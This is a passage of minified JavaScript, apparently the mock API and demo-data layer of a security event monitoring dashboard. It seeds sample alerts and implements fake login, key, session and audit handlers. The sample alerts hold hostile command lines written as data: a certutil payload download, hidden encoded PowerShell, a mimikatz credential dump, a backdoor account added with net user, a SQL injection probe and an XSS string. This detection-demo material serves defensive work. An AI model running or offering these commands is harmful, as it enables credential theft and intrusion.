Office\\root\\Office16\\WINWORD.EXE`,parentCommandLine:`"WINWORD.EXE" /n "C:\\Users\\m.condori\\Downloads\\factura.docm"`};u({ruleRef:`proc_creation_win_office_spawn_exe_from_users_directory`,events:[g(45,`C:\\Users\\m.condori\\AppData\\Roaming\\update.exe`,`C:\\Users\\m.condori\\AppData\\Roaming\\update.exe`,ie)]}),u({ruleRef:`proc_creation_win_powershell_base64_encoded_cmd`,events:[g(44,`C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe`,`powershell.exe -NoP -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=`,ie)]}),u({ruleRef:`proc_creation_win_certutil_download`,events:[g(43,`C:\\Windows\\System32\\certutil.exe`,`certutil.exe -urlcache -split -f http://203.0.113.77/p.exe C:\\Users\\Public\\p.exe`)]}),u({ruleRef:`proc_creation_win_mshta_susp_execution`,events:[g(42,`C:\\Windows\\System32\\mshta.exe`,`mshta.exe C:\\Users\\Public\\invoice.png`)]}),u({ruleRef:`proc_creation_win_rundll32_susp_activity`,events:[g(41,`C:\\Windows\\System32\\rundll32.exe`,`rundll32.exe url.dll,FileProtocolHandler C:\\Users\\Public\\p.exe`)]}),u({ruleRef:`proc_creation_win_hktl_mimikatz_command_line`,events:[g(40,`C:\\Users\\Public\\m.exe`,`m.exe "privilege::debug" "sekurlsa::logonpasswords" exit`,re,`High`)]}),u({ruleRef:`proc_creation_win_net_user_add`,events:[g(39,`C:\\Windows\\System32\\net.exe`,`net user support2 P@ssw0rd! /add`)],status:`acknowledged`}),u({ruleRef:`proc_creation_win_conhost_legacy_option`,events:[g(38,`C:\\Windows\\System32\\conhost.exe`,`conhost.exe 0xffffffff -ForceV1`,re,`High`)]}),u({ruleRef:`centinela-ssh-bruteforce`,events:Array.from({length:11},(e,t)=>s.sshFailure(c(2880)+t*8e3,`bastion-01`,`root`,`192.0.2.200`)),status:`closed`,resolution:`true_positive`,groupKey:`source.ip=192.0.2.200,host.name=bastion-01`});let ae=Array.from({length:5},(e,t)=>s.web({ts:c(4320)+t*3e3,host:`web-02`,ip:`10.20.9.5`,path:`/`,status:404,ua:`Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.example/book/nse.html)`}));u({ruleRef:`web_susp_useragents`,events:ae,status:`closed`,resolution:`false_positive`,note:`Quarterly internal vulnerability scan.`,count:5}),u({ruleRef:`centinela-web-scanning-burst`,events:ae,status:`closed`,resolution:`false_positive`,groupKey:`source.ip=10.20.9.5,host.name=web-02`}),u({ruleRef:`centinela-sudo-user-not-in-sudoers`,events:[s.auth({ts:c(5760),host:`db-01`,program:`sudo`,text:`intern : user NOT in sudoers ; TTY=pts/1 ; PWD=/home/intern ; USER=root ; COMMAND=/usr/bin/apt install htop`,action:`sudo_not_in_sudoers`,outcome:`failure`,category:`iam`,user:`intern`})],status:`closed`,resolution:`benign`}),u({ruleRef:`web_sql_injection_in_access_logs`,events:[s.web({ts:c(7200),host:`web-02`,ip:`198.51.100.140`,path:`/products`,query:`id=1%20UNION%20SELECT%20version()`,status:500,ua:`sqlmap/1.7`})],status:`closed`,resolution:`true_positive`});for(let[e,t]of[[320,!1],[319,!1],[318,!0]])s.windowsLogon({ts:c(e),host:`WS-0187`,user:`soporte`,ip:`10.20.10.31`,success:t});s.syslogMessage({ts:c(240),host:`db-01`,pid:21450,command:`/usr/local/bin/backup.sh`,peer:`10.20.0.40`});for(let e of[150,149])s.fortigateVpnLoginFail({ts:c(e),host:`fw-01`,user:`soporte`,ip:`203.0.113.77`,peer:`10.20.0.1`});s.journaldSsh({ts:c(120),host:`app-01`,user:`mquispe`,ip:`10.20.0.10`,pid:4120}),s.sysmonLinuxProcess({ts:c(119),host:`app-01`,user:`inventario`,pid:4188,image:`/usr/bin/gzip`,commandLine:`gzip -9 /var/lib/inventario/export/stock.csv`,parentImage:`/usr/bin/bash`,parentCommandLine:`/bin/bash /opt/inventario/bin/export-stock`}),s.m365SigninFailure({ts:c(130),connector:`m365-andes`,user:`ana@example.org`,ip:`203.0.113.88`}),s.mikrotikLoginFail({ts:c(140),host:`rb-01`,user:`admin`,ip:`203.0.113.90`,service:`winbox`,peer:`10.20.0.2`});for(let[e,t]of[[1500,`caddy`],[1505,`traefik`]])s.web({ts:c(e),host:`edge-01`,server:t,ip:`198.18.2.30`,path:`/`,status:200,ua:qr});let oe=c(Pr),se=oe+24*Mr+jr;l.push({alert:{id:wr(se,r),ruleId:`centinela-host-silent`,ruleTitle:`A host stopped sending events`,ruleType:`system`,level:`medium`,status:`new`,resolution:null,note:null,dedupKey:`centinela-host-silent|${Nr}`,groupKey:Nr,host:Nr,techniques:[`T1685`],tactics:[`defense-impairment`],entities:{ips:[],users:[],hosts:[Nr]},firstSeen:new Date(oe).toISOString(),lastSeen:new Date(se).toISOString(),matchedAt:new Date(se).toISOString(),count:1,author:`Ámbar`,ruleUrl:null,license:`AGPL-3.0-only`,createdAt:new Date(se).toISOString(),updatedAt:new Date(se).toISOString()},eventIds:[]});let ce=[...s.events].sort(ti),le=l.sort((e,t)=>ni(e.alert,t.alert));return{attack:i,events:ce,alerts:le.map(e=>e.alert),alertEvents:new Map(le.map(e=>[e.alert.id,e.eventIds])),rules:a.sort(ri),ruleSources:o}}function ti(e,t){return t.ts.localeCompare(e.ts)||t.id.localeCompare(e.id)}function ni(e,t){return t.lastSeen.localeCompare(e.lastSeen)||t.id.localeCompare(e.id)}function ri(e,t){return vt[t.level]-vt[e.level]||e.title.localeCompare(t.title)||e.id.localeCompare(t.id)}function T(e,t,n,r){let i={type:`about:blank`,title:t,status:e,...n?{detail:n}:{},...r?{errors:r}:{}};return y.json(i,{status:e,headers:{"Content-Type":`application/problem+json`}})}function E(e){return T(400,`Bad Request`,`The request is invalid.`,e.issues.map(e=>({path:e.path.join(`.`),message:e.message})))}function D(e){let t=new URL(e.url).searchParams,n={};for(let e of new Set(t.keys())){let r=t.getAll(e);n[e]=r.length>1?r:r[0]??``}return n}async function O(e){try{return await e.json()}catch{return}}var k=`admin`,ii=`centinela-dev`,ai=`000000`,oi={admin:k,analyst:`ana.torres`,viewer:`luis.vega`},si=`mock-csrf-token`,ci=6e4,li=1440*ci,ui=10,di={analyst:`PATCH /api/alerts/:id.POST /api/alerts/bulk.POST /api/cases.PATCH /api/cases/:id.POST /api/cases/:id/alerts.POST /api/cases/:id/alerts/remove.POST /api/cases/:id/comments.POST /api/cases/:id/close.POST /api/cases/:id/reopen.GET /api/cases/:id/summary.POST /api/cases/:id/summary.GET /api/cases/:id/evidence.POST /api/cases/:id/tasks.PATCH /api/cases/:id/tasks/:taskId.POST /api/cases/:id/runs.POST /api/cases/:id/runs/:runId/approve.POST /api/cases/:id/runs/:runId/reject.POST /api/searches.DELETE /api/searches/:id.GET /api/events/export.POST /api/ingest/upload.POST /api/archive/restore.POST /api/archive/release.GET /api/rules/new.POST /api/rules/check.POST /api/rules/try.POST /api/rules.PATCH /api/rules/:id.PUT /api/rules/:id.DELETE /api/rules/:id.POST /api/rules/:id/hunt.POST /api/rules/:id/hunt/stop.POST /api/exceptions.POST /api/exceptions/reach.PATCH /api/exceptions/:id.POST /api/exceptions/:id/end.PATCH /api/entities/:kind/:name.GET /api/inventory.POST /api/inventory.POST /api/indicators/lists.PATCH /api/indicators/lists/:id.DELETE /api/indicators/lists/:id.POST /api/indicators/lists/:id/file`.split(`.`),admin:`GET /api/accounts.POST /api/accounts.PATCH /api/accounts/:id.POST /api/accounts/:id/password.POST /api/accounts/:id/second-factor/off.GET /api/keys.POST /api/keys/:id/revoke.GET /api/tokens.POST /api/tokens.POST /api/tokens/:id/revoke.GET /api/audit.GET /api/audit/check.POST /api/audit/check.POST /api/audit/accept.POST /api/hosts.PATCH /api/hosts/:name.DELETE /api/hosts/:name.POST /api/hosts/:name/retire.POST /api/devices.PATCH /api/devices/:name.DELETE /api/devices/:name.POST /api/connectors.PATCH /api/connectors/:id.DELETE /api/connectors/:id.POST /api/connectors/:id/test.POST /api/destinations.PATCH /api/destinations/:id.DELETE /api/destinations/:id.POST /api/destinations/:id/test.POST /api/actions.PATCH /api/actions/:id.DELETE /api/actions/:id.POST /api/actions/:id/test`.split(`.`)},fi=e=>`01930f6e-8a4b-7c2d-9e1f-acc0${e.toString(16).padStart(8,`0`)}`;function pi(e){return Array.from({length:4},(t,n)=>((e*7919+n*104729+4e4)%1048576).toString(32).padStart(4,`x`).slice(-4)).join(`-`)}function mi(e,t){return{account:{id:fi(e),name:``,role:`analyst`,origin:`dashboard`,secondFactor:!1,temporaryUntil:null,createdAt:new Date(Date.now()-30*li).toISOString(),createdBy:k,lastSignInAt:null,disabledAt:null,...t},password:ii,codes:t.secondFactor?[pi(1),pi(2),pi(3)]:[]}}function hi(){let e=e=>new Date(Date.now()-e).toISOString();return{signedIn:fi(1),secondFactorFor:[],passkeysOffered:!1,provider:null,anyPassword:!1,made:10,people:[mi(1,{username:k,role:`admin`,origin:`configuration`,createdBy:null,createdAt:e(40*li),lastSignInAt:e(5*ci)}),mi(2,{username:oi.analyst,name:`Ana Torres`,secondFactor:!0,lastSignInAt:e(130*ci)}),mi(3,{username:oi.viewer,name:`Luis Vega`,role:`viewer`,lastSignInAt:e(3*li)}),mi(4,{username:`marta.rios`,name:`Marta Ríos`,createdAt:e(2*li),temporaryUntil:new Date(Date.now()+5*li).toISOString()}),mi(5,{username:`night.shift`,name:$r(`Contractor`,w.script),disabledAt:e(9*li),lastSignInAt:e(12*li)})]}}var A=hi(),gi=()=>A.provider;function _i(){A.anyPassword=!0}var vi=(e,t)=>e.toLowerCase()===t.toLowerCase(),yi=e=>A.people.find(({account:t})=>vi(t.username,e)),bi=()=>A.people.find(({account:e})=>e.id===A.signedIn);function xi({account:e,codes:t}){let n=A.secondFactorFor.includes(e.role);return{id:e.id,username:e.username,name:e.name,role:e.role,origin:e.origin,secondFactor:e.secondFactor,secondFactorRequired:n,recoveryCodes:t.length,pending:e.temporaryUntil===null?n&&!e.secondFactor?`second-factor`:null:`password`,expiresAt:new Date(Date.now()+720*ci).toISOString()}}function Si(e){let t=e===null?void 0:yi(e);if(e!==null&&t===void 0)throw Error(`no account ${e}`);return A.signedIn=t?.account.id??null,t===void 0?null:xi(t)}function Ci(){let e=bi();return e===void 0?null:xi(e)}var wi=(e=!1)=>A.people.map(({account:e})=>e).filter(t=>e||t.disabledAt===null&&t.role!==`viewer`).map(({id:e,username:t,name:n})=>({id:e,username:t,name:n})),j=()=>bi()!==void 0,M=()=>bi()?.account.username??`admin`,Ti=()=>T(401,`Unauthorized`,`Sign in to continue`),N=(e,t,n)=>T(e,`Refused`,n,[{path:t,message:n}]),P=e=>T(409,`Conflict`,`The account cannot be changed so`,[{path:e,message:e}]),Ei=v.all(`/api/*`,({request:e})=>{let t=bi();if(t===void 0)return;let n=new URL(e.url),{pending:r}=xi(t);if(r!==null&&!n.pathname.startsWith(`/api/auth/`))return N(403,r,`the account cannot do anything else yet`);for(let r of[`analyst`,`admin`])if(!He(t.account.role,r))for(let t of di[r]){let[i,a=``]=t.split(` `);if(i===e.method&&Ht(n,a).matches)return N(403,`role`,`needs ${r}`)}});function Di(e,{account:t},n){let r=e=>N(400,e,`Choose another password`);return e.length<12?r(`too-short`):e===n?r(`same`):e.toLowerCase().includes(t.username.toLowerCase())?r(`has-username`):new Set(e).size<5?r(`repeated`):void 0}async function Oi(e,t,n){let r=bi();if(r===void 0)return Ti();let i=t.safeParse(await O(e));return i.success?n(r,i.data):E(i.error)}var ki=(e,t)=>A.anyPassword||t===e.password,Ai=()=>N(403,`password-wrong`,`That is not your password`);function ji(e,t){let n=t.replace(/[\s-]/g,``);if(/^\d{6}$/.test(n))return n!==ai;let r=e.codes.filter(e=>e!==t.trim().toLowerCase()),i=r.length<e.codes.length;return e.codes=r,i}var Mi=(e,t,n)=>Oi(e,t,(e,t)=>{if(!ki(e,t.password))return Ai();if(e.account.secondFactor&&!A.anyPassword){if(t.code===void 0)return N(403,`code-needed`,`A code is needed`);if(!ji(e,t.code))return N(403,`code-wrong`,`The code is not right`)}return n(e.account,t)});function Ni(e,n){let r=(t,n)=>e({actor:M(),action:t,target:n?.id??null,details:n?{username:n.username}:{}}),i=e=>(A.made+=ui,e.codes=Array.from({length:ui},(e,t)=>pi(A.made+t)),{codes:e.codes}),a=(e,t)=>{if(!j())return Ti();let n=A.people.find(({account:t})=>t.id===e.id);return n===void 0?T(404,`Not Found`,`Account not found`):t(n)},o=e=>(A.made+=1,e.password=pi(A.made*31),e.account.temporaryUntil=new Date(Date.now()+7*li).toISOString(),e.password);return[v.get(`/api/auth/me`,()=>{let e=bi();return e===void 0?Ti():y.json(xi(e))}),v.get(`/api/auth/setup`,()=>{let e={needed:A.people.length===0,passkeys:A.passkeysOffered,provider:A.provider?.name??null};return y.json(e)}),v.post(`/api/auth/setup`,async({request:e})=>{let t=(e,t)=>N(e,t,t);if(A.people.length>0)return t(409,`setup-done`);let n=Pt.safeParse(await O(e));if(!n.success)return E(n.error);let{code:r,username:i,name:a,password:o}=n.data;if(r!==`the-code-of-the-installer`)return t(403,`setup-code`);let s=Di(o,{account:{username:i}},``);if(s)return s;let c=mi(1,{username:i,name:a,role:`admin`,createdBy:null});return c.password=o,A.people=[c],A.signedIn=c.account.id,document.cookie=`${Fe}=${si}; Path=/; Secure; SameSite=Strict`,y.json(xi(c),{status:201})}),v.post(`/api/auth/login`,async({request:t})=>{let n=dt.safeParse(await O(t));if(!n.success)return E(n.error);let{username:i,password:a,code:o}=n.data,s=t=>e({actor:i,action:`auth.login_failed`,target:null,details:t===void 0?{}:{reason:t}}),c=yi(i)??(A.anyPassword?yi(`admin`):void 0);if(!c||c.account.disabledAt!==null||!ki(c,a))return s(),T(401,`Unauthorized`,`Wrong user name or password`);let{account:l}=c;if(l.temporaryUntil!==null&&Date.parse(l.temporaryUntil)<Date.now())return s(`temporary-expired`),N(401,`temporary-expired`,`The temporary password has expired`);if(l.secondFactor&&!A.anyPassword){if(o===void 0)return N(401,`code-needed`,`A code is needed`);if(!ji(c,o))return s(`code-wrong`),N(401,`code-wrong`,`The code is not right`)}return A.signedIn=l.id,l.lastSignInAt=new Date().toISOString(),r(`auth.login`),document.cookie=`${Fe}=${si}; Path=/; Secure; SameSite=Strict`,y.json(xi(c))}),v.post(`/api/auth/logout`,()=>j()?(r(`auth.logout`),A.signedIn=null,new y(null,{status:204})):Ti()),v.post(`/api/auth/password`,({request:e})=>Oi(e,$e,(e,{current:t,password:i})=>e.account.origin===`configuration`?P(`configuration`):ki(e,t)?Di(i,e,t)||(e.password=i,e.account.temporaryUntil=null,n(e.account.username,`password`),r(`auth.password`),y.json(xi(e))):Ai())),v.post(`/api/auth/second-factor/draft`,({request:e})=>Mi(e,Tt,e=>{let t=`JBSWY3DPEHPK3PXPJBSWY3DPEHPK3PXP`,n=`Ambar:${encodeURIComponent(e.username)}`,r=new URLSearchParams({secret:t,issuer:`Ambar`}).toString(),i={secret:t.replace(/(.{4})(?=.)/g,`$1 `),uri:`otpauth://totp/${n}?${r.replaceAll(`+`,`%20`)}`,draft:`draft-of-${e.id}`};return y.json(i)})),v.post(`/api/auth/second-factor`,({request:e})=>Oi(e,Lt,(e,{draft:t,code:a})=>{let o=a.replace(/[\s-]/g,``),s=/^\d{6}$/.test(o)&&o!==`000000`;return t!==`draft-of-${e.account.id}`||!s?N(400,`code-wrong`,`The code is not right`):(e.account.secondFactor||n(e.account.username,`revoked`),e.account.secondFactor=!0,r(`auth.second_factor_on`),y.json(i(e)))})),v.post(`/api/auth/second-factor/off`,({request:e})=>Oi(e,jt,(e,{password:t,code:n})=>A.secondFactorFor.includes(e.account.role)?P(`second-factor-required`):ki(e,t)?ji(e,n)?(e.account.secondFactor=!1,e.codes=[],r(`auth.second_factor_off`),new y(null,{status:204})):N(403,`code-wrong`,`The code is not right`):Ai())),v.post(`/api/auth/recovery-codes`,({request:e})=>Mi(e,Tt,({username:e})=>{let t=yi(e);return t===void 0?Ti():(r(`auth.recovery_codes`),y.json(i(t)))})),v.get(`/api/accounts`,()=>{if(!j())return Ti();let e=A.people.map(({account:e})=>e);return y.json({items:e.toSorted((e,t)=>Number(e.disabledAt!==null)-Number(t.disabledAt!==null)||e.username.localeCompare(t.username,`en`))})}),v.post(`/api/accounts`,async({request:e})=>{if(!j())return Ti();let n=t.safeParse(await O(e));if(!n.success)return E(n.error);if(yi(n.data.username))return P(`username-taken`);A.made+=1;let i=mi(A.made,{...n.data,createdAt:new Date().toISOString(),createdBy:M()}),a=o(i);return A.people.push(i),r(`account.create`,i.account),y.json({account:i.account,temporaryPassword:a},{status:201})}),v.patch(`/api/accounts/:id`,async({params:e,request:t})=>{let i=mt.safeParse(await O(t));if(!i.success)return E(i.error);let{name:o,role:s,disabled:c}=i.data;return a(e,({account:e})=>{if(s!==void 0||c!==void 0){if(e.id===A.signedIn)return P(`own-account`);if(e.origin===`configuration`)return P(`configuration`)}return o!==void 0&&(e.name=o),s!==void 0&&(e.role=s),c!==void 0&&(e.disabledAt=c?new Date().toISOString():null),c&&n(e.username,`revoked`),r(`account.update`,e),y.json(e)})}),v.post(`/api/accounts/:id/password`,({params:e})=>a(e,e=>{if(e.account.id===A.signedIn)return P(`own-account`);if(e.account.origin===`configuration`)return P(`configuration`);let t=o(e);return n(e.account.username,`password`),r(`account.password`,e.account),y.json({account:e.account,temporaryPassword:t})})),v.post(`/api/accounts/:id/second-factor/off`,({params:e})=>a(e,e=>e.account.id===A.signedIn?P(`own-account`):(e.account.secondFactor=!1,e.codes=[],r(`account.second_factor_off`,e.account),y.json(e.account))))]}var Pi=864e5,Fi=e=>`01930f6e-8a4b-7c2d-9e1f-ab5e${e.toString(16).padStart(8,`0`)}`;function Ii(){let e=e=>new Date(Date.now()+e*Pi).toISOString(),t=(e,t)=>({id:Fi(e),...t});return{made:10,keys:[t(1,{name:`Weekly report`,prefix:`amb_V2Vla2x5`,username:k,role:`viewer`,createdAt:e(-20),expiresAt:e(70),lastUsedAt:e(-.2),ended:null}),t(2,{name:`Ticketing`,prefix:`amb_VGlja2V0`,username:oi.analyst,role:`analyst`,createdAt:e(-60),expiresAt:e(120),lastUsedAt:e(-.01),ended:null}),t(3,{name:`First try`,prefix:`amb_Rmlyc3Qg`,username:k,role:`analyst`,createdAt:e(-31),expiresAt:e(-1),lastUsedAt:null,ended:`expired`})]}}var Li=Ii();function Ri(e,t){for(let n of Li.keys)n.username===e&&n.ended===null&&(n.ended=t)}function zi(e){let t=()=>T(401,`Unauthorized`,`Sign in to continue`),n=e=>j()?y.json({items:e}):t(),r=(n,r)=>{if(!j())return t();let i=r.find(e=>e.id===n);if(i===void 0)return T(404,`Not Found`,`Key not found`);if(i.ended===null){i.ended=`revoked`;let{name:t,prefix:n,username:r}=i,a={name:t,prefix:n,username:r};e({actor:M(),action:`key.revoke`,target:i.id,details:a})}return y.json(i)},i=()=>Li.keys.filter(({username:e})=>e===M());return[v.get(`/api/auth/keys`,()=>n(i())),v.get(`/api/keys`,()=>n(Li.keys)),v.post(`/api/auth/keys/:id/revoke`,({params:e})=>r(e.id,i())),v.post(`/api/keys/:id/revoke`,({params:e})=>r(e.id,Li.keys)),v.post(`/api/auth/keys`,({request:t})=>Mi(t,fe,(t,{name:n,role:r,days:a})=>{if(!He(t.role,r))return N(403,`role`,`more than its account`);if(i().filter(({ended:e})=>e===null).length>=10)return P(`too-many-keys`);Li.made+=1;let o=`amb_mock${Li.made.toString(16).padStart(39,`0`)}`,s={id:Fi(Li.made),name:n,prefix:o.slice(0,12),username:t.username,role:r,createdAt:new Date().toISOString(),expiresAt:new Date(Date.now()+a*Pi).toISOString(),lastUsedAt:null,ended:null};Li.keys.unshift(s);let c={name:n,prefix:s.prefix,role:r,expiresAt:s.expiresAt};e({actor:t.username,action:`key.create`,target:s.id,details:c});let l={key:s,secret:o};return y.json(l,{status:201})}))]}var Bi=`bW9jay1jaGFsbGVuZ2U`,Vi=`https://id.example/authorize?state=1`,Hi=6e4,Ui=1440*Hi,Wi=e=>`01930f6e-8a4b-7c2d-9e1f-ab5f${e.toString(16).padStart(8,`0`)}`,Gi=e=>({...e,origin:window.location.origin}),Ki=`Mozilla/5.0 (iPhone; CPU iPhone OS 26_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/26.1 Mobile/15E148 Safari/604.1`,qi=`Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:145.0) Gecko/20100101 Firefox/145.0`;function Ji(){let e=e=>new Date(Date.now()-e).toISOString(),t=(e,t)=>({id:Wi(e),expiresAt:new Date(Date.now()+720*Hi).toISOString(),...t});return{made:10,passkeys:[{username:k,credentialId:`b2ZmaWNlLWxhcHRvcA`,passkey:{id:Wi(1),name:`Office laptop`,synced:!1,createdAt:e(20*Ui),lastUsedAt:e(Ui)}}],sessions:[t(2,{current:!0,signedInWith:`password`,ip:`192.0.2.20`,userAgent:navigator.userAgent,createdAt:e(5*Hi),lastSeenAt:e(0)}),t(3,{current:!1,signedInWith:`passkey`,ip:`198.51.100.44`,userAgent:Ki,createdAt:e(300*Hi),lastSeenAt:e(40*Hi)}),t(4,{current:!1,signedInWith:`password`,ip:`192.0.2.31`,userAgent:qi,createdAt:e(540*Hi),lastSeenAt:e(90*Hi)})]}}var F=Ji();function Yi(e){F.passkeys=F.passkeys.filter(t=>t.username!==e),F.sessions=F.sessions.filter(({current:e})=>e)}function Xi(e){let t=()=>T(401,`Unauthorized`,`Sign in to continue`),n=()=>F.passkeys.filter(({username:e})=>e===M()),r=e=>j()?y.json({items:e}):t(),i=t=>{let n=F.sessions.filter(e=>e.current||t!==void 0&&e.id!==t),r=F.sessions.length-n.length;if(F.sessions=n,r>0){let t={sessions:r};e({actor:M(),action:`auth.sessions_end`,target:null,details:t})}return r};return[v.post(`/api/auth/login/passkey/challenge`,()=>y.json({challenge:Bi})),v.post(`/api/auth/login/passkey`,async({request:t})=>{let n=c.safeParse(await O(t));if(!n.success)return E(n.error);let r=F.passkeys.find(e=>e.credentialId===n.data.credentialId);if(r===void 0)return N(401,`passkey-unknown`,`It opens no account`);let{name:i}=r.passkey,a=Si(r.username);return e({actor:M(),action:`auth.login`,target:null,details:{passkey:i}}),y.json(a)}),v.get(`/api/auth/passkeys`,()=>r(n().map(({passkey:e})=>Gi(e)))),v.post(`/api/auth/passkeys/draft`,({request:e})=>Mi(e,Be,({id:e,username:t,name:r})=>{let i={challenge:Bi,user:{id:btoa(e).replace(/=+$/,``),name:t,displayName:r||t},exclude:n().map(({credentialId:e})=>e)};return y.json(i)})),v.post(`/api/auth/passkeys`,async({request:r})=>{if(!j())return t();let i=It.safeParse(await O(r));if(!i.success)return E(i.error);if(n().length>=10)return P(`too-many-passkeys`);F.made+=1;let{name:a,credentialId:o}=i.data,s={id:Wi(F.made),name:a,synced:!0,createdAt:new Date().toISOString(),lastUsedAt:null};F.passkeys.unshift({username:M(),credentialId:o,passkey:s});let c={name:a,address:window.location.origin,synced:s.synced};return e({actor:M(),action:`auth.passkey_add`,target:s.id,details:c}),y.json(Gi(s),{status:201})}),v.delete(`/api/auth/passkeys/:id`,({params:r})=>{if(!j())return t();let i=n().find(({passkey:e})=>e.id===r.id);if(i===void 0)return T(404,`Not Found`,`Passkey not found`);F.passkeys=F.passkeys.filter(e=>e!==i);let{id:a,name:o}=i.passkey;return e({actor:M(),action:`auth.passkey_remove`,target:a,details:{name:o}}),new y(null,{status:204})}),v.get(`/api/auth/provider`,()=>{if(!j())return t();let e=gi(),n=e?.linked[M()],r={provider:e&&{name:e.name,linked:n===void 0?null:{shownAs:n,since:new Date(Date.now()-3*Ui).toISOString(),lastUsedAt:new Date(Date.now()-90*Hi).toISOString()}}};return y.json(r)}),v.post(`/api/auth/provider/link`,({request:e})=>Mi(e,Ye,()=>y.json({url:Vi}))),v.delete(`/api/auth/provider`,()=>{if(!j())return t();let n=gi(),r=M(),i=n?.linked[r];return n===null||i===void 0?T(404,`Not Found`,`This account is not connected`):(n.linked=Object.fromEntries(Object.entries(n.linked).filter(([e])=>e!==r)),e({actor:r,action:`auth.provider_unlink`,target:null,details:{provider:n.name,as:i}}),new y(null,{status:204}))}),v.post(`/api/auth/login/provider/code`,async({request:e})=>{let t=Ue.safeParse(await O(e));if(!t.success)return E(t.error);if(t.data.code===`000000`)return N(401,`code-wrong`,`The code is not right`);let[n]=Object.keys(gi()?.linked??{});return n===void 0?N(401,`provider-late`,`It took too long`):y.json(Si(n))}),v.get(`/api/auth/sessions`,()=>r(F.sessions)),v.post(`/api/auth/sessions/end-others`,()=>j()?y.json({ended:i()}):t()),v.post(`/api/auth/sessions/:id/end`,({params:e})=>j()?i(String(e.id))===0?T(404,`Not Found`,`Session not found`):new y(null,{status:204}):t())]}function Zi(e,t){return e.toString(16).padStart(t,`0`)}function Qi(e){return`01930f6e-8a4b-7c2d-9e1f-${Zi(e,12)}`}function $i(){let e=e=>new Date(Date.now()-e*6e4).toISOString();return{nextId:100,records:{at:e(180),entries:1284,since:e(43200),found:[],total:0,otherSecret:!1},tokens:[{id:Qi(1),label:`web-01 log shipper`,prefix:`cnt_Q2VudGlu`,sources:[`nginx_access`,`linux_auth`],hosts:[`web-01`],createdAt:e(4320),lastUsedAt:e(2),revokedAt:null},{id:Qi(2),label:`old bastion agent`,prefix:`cnt_b2xkYWdl`,sources:[],hosts:[],createdAt:e(43200),lastUsedAt:e(14400),revokedAt:e(10080)}],audit:[{id:Qi(10),at:e(5),actor:k,action:`auth.login`,target:null,ip:`192.0.2.10`,details:{}},{id:Qi(11),at:e(60),actor:`<script>alert(1)<\/script>`,action:`auth.login_failed`,target:null,ip:`203.0.113.66`,details:{}}]}}var I=$i(),ea=()=>T(401,`Unauthorized`,`Sign in to continue`);function ta(e,t={}){I.records={...I.records,found:e.slice(0,20),total:e.length,...t}}var L=e=>{I.nextId+=1,I.audit.unshift({...e,id:Qi(I.nextId),at:new Date().toISOString(),ip:`127.0.0.1`})};function na(e){I.nextId+=1;let t=`cnt_mock${Zi(I.nextId,39)}`,n={id:Qi(I.nextId),label:e.label,prefix:t.slice(0,12),sources:e.sources,hosts:e.hosts,createdAt:new Date().toISOString(),lastUsedAt:null,revokedAt:null};return I.tokens.unshift(n),L({actor:M(),action:`token.create`,target:n.id,details:{label:n.label,sources:n.sources,hosts:n.hosts}}),{token:n,secret:t}}function ra(e){for(let t of I.tokens)t.label===e&&t.lastUsedAt===null&&t.revokedAt===null&&(t.revokedAt=new Date().toISOString(),L({actor:M(),action:`token.revoke`,target:t.id,details:{label:e}}))}function ia(e){let t=I.tokens.filter(({hosts:t,revokedAt:n})=>n===null&&t.length===1&&t[0]===e);for(let e of t)e.revokedAt=new Date().toISOString();return t.length}function aa(){return[...Ni(L,(e,t)=>{Ri(e,t),Yi(e)}),...Xi(L),...zi(L),v.get(`/api/tokens`,()=>j()?y.json({items:I.tokens}):ea()),v.post(`/api/tokens`,async({request:e})=>{if(!j())return ea();let t=lt.safeParse(await O(e));return t.success?y.json(na(t.data),{status:201}):E(t.error)}),v.post(`/api/tokens/:id/revoke`,({params:e})=>{if(!j())return ea();let t=I.tokens.find(t=>t.id===e.id);return t?(t.revokedAt||(t.revokedAt=new Date().toISOString(),L({actor:M(),action:`token.revoke`,target:t.id,details:{label:t.label}})),y.json(t)):T(404,`Not Found`,`Token not found`)}),v.get(`/api/audit`,({request:e})=>{if(!j())return ea();let t=new URL(e.url).searchParams.get(`action`),n=t?t.split(`,`):void 0,r=I.audit.filter(e=>!n||n.includes(e.action));return y.json({items:r,nextCursor:null})}),v.get(`/api/audit/check`,()=>j()?y.json(I.records):ea()),v.post(`/api/audit/check`,()=>j()?(I.records={...I.records,at:new Date().toISOString()},y.json(I.records)):ea()),v.post(`/api/audit/accept`,async({request:e})=>{if(!j())return ea();let t=ue.safeParse(await O(e));return t.success?I.records.total===0?T(409,`Conflict`,`Everything is as it was written`):(L({actor:M(),action:`audit.accept`,target:null,details:{reason:t.data.reason}}),ta([],{at:new Date().toISOString(),otherSecret:!1}),y.json(I.records)):E(t.error)})]}var oa=864e5,sa={from:70,to:41},ca=e=>new Date(Date.now()-e*oa).toISOString().slice(0,10),R={enabled:!0,problem:null,days:Array.from({length:sa.from-sa.to+1},(e,t)=>{let n=41200+t*7919%9e3;return{day:ca(sa.from-t),events:n,bytes:n*62,storedBytes:n*1100,state:`archived`,until:null,problem:null}})},la=({from:e=``,to:t=`9`})=>({day:n})=>n>=e&&n<=t;function ua(e,t){let n=la(e);return R={...R,days:R.days.map(e=>n(e)?t(e):e)},R.days.filter(n).length}var da=e=>y.json({...R,days:R.days.filter(la(e))});function fa(){let e=R.days.filter(({state:e})=>e===`waiting`).at(-1)?.day;ua({},t=>t.day===e?{...t,state:`restored`}:t.state===`restored`&&Date.parse(t.until??``)<=Date.now()?{...t,state:`archived`,until:null}:t)}function pa(){return[v.get(`/api/archive`,({request:e})=>{let t=Oe.safeParse(D(e));if(!t.success)return E(t.error);let n=da(t.data);return fa(),n}),v.post(`/api/archive/restore`,async({request:e})=>{let t=je.safeParse(await O(e));if(!t.success)return E(t.error);let{keepDays:n,...r}=t.data;if(!R.enabled)return T(409,`Conflict`,`The server keeps no archive`);let i=new Date(Date.now()+n*oa).toISOString(),a=ua(r,e=>({...e,state:e.state===`restored`?`restored`:`waiting`,until:i,problem:null}));return a===0?T(404,`Not Found`,`No day of that range is in the archive`):(L({actor:M(),action:`events.restore`,target:null,details:{...r,days:a,keepDays:n}}),new y(da(r).body,{status:202,headers:{"content-type":`application/json`}}))}),v.post(`/api/archive/release`,async({request:e})=>{let t=we.safeParse(await O(e));if(!t.success)return E(t.error);let n=new 